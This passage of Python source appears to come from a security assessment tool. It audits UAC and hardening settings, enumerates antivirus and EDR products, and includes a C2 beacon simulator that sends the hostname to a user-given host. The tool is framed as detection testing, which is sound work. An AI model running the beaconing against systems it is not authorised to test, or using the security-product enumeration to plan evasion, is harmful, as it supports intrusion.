        rows.append((label, enabled, risky))
    _report("token privileges", rows, ("privilege", "state", "sensitive"))
    K32.CloseHandle(handle)
    return 0


# ============================================================= uac =========

UAC_KEYS = (
    ("EnableLUA", winreg.HKEY_LOCAL_MACHINE,
     r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", 1),
    ("ConsentPromptBehaviorAdmin", winreg.HKEY_LOCAL_MACHINE,
     r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", 5),
    ("PromptOnSecureDesktop", winreg.HKEY_LOCAL_MACHINE,
     r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", 1),
    ("FilterAdministratorToken", winreg.HKEY_LOCAL_MACHINE,
     r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", 0),
    ("LocalAccountTokenFilterPolicy", winreg.HKEY_LOCAL_MACHINE,
     r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", 0),
    ("EnableInstallerDetection", winreg.HKEY_LOCAL_MACHINE,
     r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", 1),
    ("EnableSecureUIAPaths", winreg.HKEY_LOCAL_MACHINE,
     r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", 1),
) if winreg else ()


@register("uac", "pc", "assess User Account Control configuration",
          "szn uac")
def cmd_uac(argv):
    _parser("uac", "Read the UAC policy values and flag the weak combinations.").parse_args(argv)
    if _need_windows("uac"):
        return 1
    rows = []
    weak = []
    for name, hive, sub, expected in UAC_KEYS:
        value = _registry_value(hive, sub, name)
        state = "unset" if value is None else value
        flag = ""
        if name == "EnableLUA" and value == 0:
            flag = "UAC OFF"
        elif name == "ConsentPromptBehaviorAdmin" and value in (0,):
            flag = "auto-elevate"
        elif name == "PromptOnSecureDesktop" and value == 0:
            flag = "no secure desktop"
        elif name == "LocalAccountTokenFilterPolicy" and value == 1:
            flag = "remote admin allowed"
        elif name == "FilterAdministratorToken" and value == 0:
            flag = "built-in admin unfiltered"
        if flag:
            weak.append(flag)
        rows.append((name, state, expected, flag))
    _report("UAC policy", rows, ("value", "current", "hardened", "finding"))
    if weak:
        print(style("  " + " · ".join(weak), YELLOW))
    return 0


# ============================================================= edr =========

AV_HINTS = ("defender", "msmpeng", "crowdstrike", "csagent", "sentinel", "csfalcon",
            "carbonblack", "cb.exe", "cylance", "sophos", "mcafee", "symantec",
            "trend", "kaspersky", "bitdefender", "elastic-endpoint", "tanium",
            "cortex", "xagt", "falcon", "traps", "sepm", "mdm")


@register("edr", "pc", "assess endpoint detection coverage",
          "szn edr")
def cmd_edr(argv):
    _parser("edr", "Enumerate security products, Defender state, AMSI providers, ETW sessions.").parse_args(argv)
    if _need_windows("edr"):
        return 1

    rows = []
    code, out = powershell(
        "Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct "
        "| Select-Object displayName,productState | ConvertTo-Json -Compress")
    if code == 0 and out.strip():
        import json as _json
        try:
            data = _json.loads(out)
            data = data if isinstance(data, list) else [data]
            for item in data:
                state = int(item.get("productState") or 0)
                enabled = bool(state & 0x1000)
                updated = ((state >> 4) & 0xF) == 0
                rows.append(("av", item.get("displayName", "?"),
                             f"enabled={enabled} updated={updated}"))
        except Exception:
            pass

    code, out = powershell(
        "(Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled,"
        "BehaviorMonitorEnabled,IoavProtectionEnabled,AntivirusSignatureAge,"
        "AntispywareSignatureAge | ConvertTo-Json -Compress)")
    if code == 0 and out.strip():
        import json as _json
        try:
            d = _json.loads(out)
            rows.append(("defender", "real-time",
                         f"am={d.get('AMServiceEnabled')} rt={d.get('RealTimeProtectionEnabled')} "
                         f"bm={d.get('BehaviorMonitorEnabled')} sig_age={d.get('AntivirusSignatureAge')}"))
        except Exception:
            pass

    code, out = powershell(
        "Get-Process | Where-Object { $_.ProcessName -match 'msmpeng|csagent|csfalcon|"
        "cb|cylance|sophos|mcafee|symantec|tanium|xagt|traps|mdm' } "
        "| Select-Object -ExpandProperty ProcessName -Unique")
    if code == 0:
        for name in out.split():
            rows.append(("process", name.strip(), "running"))

    code, out = run(["reg", "query", r"HKLM\SOFTWARE\Microsoft\AMSI\Providers"], timeout=10)
    if code == 0:
        providers = re.findall(r"\{[0-9A-Fa-f-]{36}\}", out)
        rows.append(("amsi", "providers", str(len(providers))))

    code, out = run(["logman", "query", "-ets"], timeout=15)
    if code == 0:
        rows.append(("etw", "sessions", str(len([l for l in out.splitlines() if l.strip()]) - 2)))

    _report("detection surface", rows, ("kind", "name", "state"))
    print(style("  a clean box with one AV product and no EDR agent is the "
                "baseline this table exists to break", DIM, GREY))
    return 0


# ============================================================== c2 =========

@register("c2", "pc", "generate recognizable command-and-control test traffic",
          "szn c2 listen -p 8443 | szn c2 sim --host 127.0.0.1 -p 8443 -n 5")
def cmd_c2(argv):
    p = _parser("c2", "Beacon simulator plus listener, so network detections have a known signal.")
    sub = p.add_subparsers(dest="mode", required=True)
    l = sub.add_parser("listen")
    l.add_argument("-p", "--port", type=int, default=8443)
    s = sub.add_parser("sim")
    s.add_argument("--host", required=True)
    s.add_argument("-p", "--port", type=int, default=8443)
    s.add_argument("-n", "--count", type=int, default=5)
    s.add_argument("--interval", type=float, default=5.0)
    s.add_argument("--jitter", type=float, default=0.3)
    s.add_argument("--mode", choices=("http", "dns", "tcp"), default="http")
    a = p.parse_args(argv)

    if a.mode == "listen":
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(("0.0.0.0", a.port))
        server.listen(8)
        print(style(f"  c2 listener on 0.0.0.0:{a.port} — ctrl-c to stop", CYAN), flush=True)
        try:
            while True:
                conn, addr = server.accept()
                conn.settimeout(0.4)
                data = b""
                try:
                    while len(data) < 65535:
                        chunk = conn.recv(65535)
                        if not chunk or len(chunk) < 65535:
                            data += chunk
                            break
                        data += chunk
                except socket.timeout:
                    pass
                stamp = time.strftime("%H:%M:%S")
                # flush matters: when this runs detached, stdout is a block-
                # buffered file and an unflushed line never reaches the log.
                print(f"  {style(stamp, GREY)}  {style(addr[0], PURPLE)}  "
                      f"{data[:120].decode('utf-8', 'replace')}", flush=True)
                try:
                    conn.sendall(b"SZN-ACK")
                    conn.shutdown(socket.SHUT_WR)
                except OSError:
                    pass
                conn.close()
        except KeyboardInterrupt:
            pass
        finally:
            server.close()
        return 0

    print(style(f"  beacon   {a.mode} -> {a.host}:{a.port}  n={a.count} "
                f"interval={a.interval}s jitter={a.jitter}", PURPLE))
    sent = 0
    for i in range(a.count):
        ident = rand_token(10)
        if a.mode == "http":
            url = f"http://{a.host}:{a.port}/api/v1/telemetry"
            body = ('{"id":"%s","seq":%d,"host":"%s"}' % (ident, i, socket.gethostname()))
            r = __import__("modules.common", fromlist=["req"]).req(
                url, "POST", body, {"Content-Type": "application/json",
                                    "X-Session": ident}, timeout=5)
            print(f"  {i + 1:>2}  POST {url}  -> {r.status or r.error}")
        elif a.mode == "dns":
            label = base64.b32encode(ident.encode()).decode().lower().strip("=")
            query = f"{label[:24]}.beacon.{a.host}".rstrip(".")
            try:
                socket.getaddrinfo(query, None)
                print(f"  {i + 1:>2}  DNS  {query}  -> resolved")
            except Exception as exc:
                print(f"  {i + 1:>2}  DNS  {query}  -> {exc.__class__.__name__}")
        else:
            try:
                sock = socket.create_connection((a.host, a.port), 5)
                sock.sendall(ident.encode())
                sock.recv(64)
                sock.close()
                print(f"  {i + 1:>2}  TCP  {a.host}:{a.port}  -> ack")
            except Exception as exc:
                print(f"  {i + 1:>2}  TCP  {a.host}:{a.port}  -> {exc.__class__.__name__}")
        sent += 1
        if i + 1 < a.count:
            delay = a.interval * (1 + random.uniform(-a.jitter, a.jitter))
            time.sleep(max(0.0, delay))
    print(style(f"  sent {sent} beacon(s); interval jitter is the detection signature",
                DIM, GREY))
    return 0


# =========================================================== expval ========

CHECKS = (
    ("smbv1", "SMBv1 protocol", "high"),
    ("smbsign", "SMB signing required", "high"),
    ("llmnr", "LLMNR disabled", "medium"),
    ("wdigest", "WDigest caching off", "high"),
    ("nla", "RDP network-level auth", "high"),
    ("uac", "UAC full prompts", "high"),
    ("aie", "AlwaysInstallElevated off", "high"),
    ("pointprint", "Point and Print restricted", "high"),
    ("lsappl", "LSA protection on", "medium"),
    ("credguard", "Credential Guard on", "medium"),
    ("smbguest", "SMB guest auth blocked", "medium"),
)


def _check_one(name: str) -> tuple[str, str, str]:
    if name == "smbv1":
        v = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters", "SMB1")
        return ("fail", "SMB1=1") if v == 1 else ("pass", "SMB1 not enabled")
    if name == "smbsign":
        v = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters",
                            "RequireSecuritySignature")
        return ("fail", "not required") if v in (0, None) else ("pass", "required")
    if name == "llmnr":
        v = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SOFTWARE\Policies\Microsoft\Windows NT\DNSClient", "EnableMulticast")
        return ("fail", "enabled") if v in (1, None) else ("pass", "disabled")
    if name == "wdigest":
        v = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest",
                            "UseLogonCredential")
        return ("fail", "plaintext logon creds cached") if v == 1 else ("pass", "not caching")
    if name == "nla":
        v = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp",
                            "UserAuthentication")
        return ("fail", "NLA off") if v == 0 else ("pass", "NLA on")
    if name == "uac":
        v = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", "EnableLUA")
        c = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
                            "ConsentPromptBehaviorAdmin")
        return ("fail", f"EnableLUA={v} consent={c}") if v == 0 or c == 0 else ("pass", "on")
    if name == "aie":
        v = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SOFTWARE\Policies\Microsoft\Windows\Installer", "AlwaysInstallElevated")
        return ("fail", "HKLM policy = 1") if v == 1 else ("pass", "off")
    if name == "pointprint":
        v = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint",
                            "RestrictDriverInstallationToAdministrators")
        return ("fail", "driver install not restricted") if v in (0, None) else ("pass", "restricted")
    if name == "lsappl":
        v = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SYSTEM\CurrentControlSet\Control\Lsa", "RunAsPPL")
        return ("fail", "RunAsPPL unset") if not v else ("pass", "RunAsPPL set")
    if name == "credguard":
        v = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SYSTEM\CurrentControlSet\Control\Lsa", "LsaCfgFlags")
        return ("fail", "Credential Guard off") if not v else ("pass", "on")
    if name == "smbguest":
        v = _registry_value(winreg.HKEY_LOCAL_MACHINE,
                            r"SYSTEM\CurrentControlSet\Services\LanmanWorkstation\Parameters",
                            "AllowInsecureGuestAuth")
        return ("fail", "guest auth allowed") if v == 1 else ("pass", "blocked")
    return ("info", "unknown")


@register("expval", "pc", "validate known local weaknesses",
          "szn expval [--only smbv1,llmnr] [--list]")
def cmd_expval(argv):
    p = _parser("expval", "Run the local configuration checks that map to known exploit paths.")
    p.add_argument("--only", help="comma list of check names")
    p.add_argument("--list", action="store_true")
    a = p.parse_args(argv)
    if a.list:
        for name, desc, sev in CHECKS:
            print(f"  {style(name.ljust(10), PURPLE)} {desc}  {style(sev, DIM, GREY)}")
        return 0
    if _need_windows("expval"):
        return 1
    wanted = [c.strip() for c in a.only.split(",")] if a.only else [c[0] for c in CHECKS]
    rows = []
    failed = 0
    for name, desc, sev in CHECKS:
        if name not in wanted:
            continue
        state, detail = _check_one(name)
        if state == "fail":
            failed += 1
        rows.append((state.upper(), name, desc, detail[:52]))
    _report("local weakness checks", rows, ("state", "check", "control", "detail"))
    print(style(f"  {failed} check(s) failing", RED if failed else GREEN))
    return 0
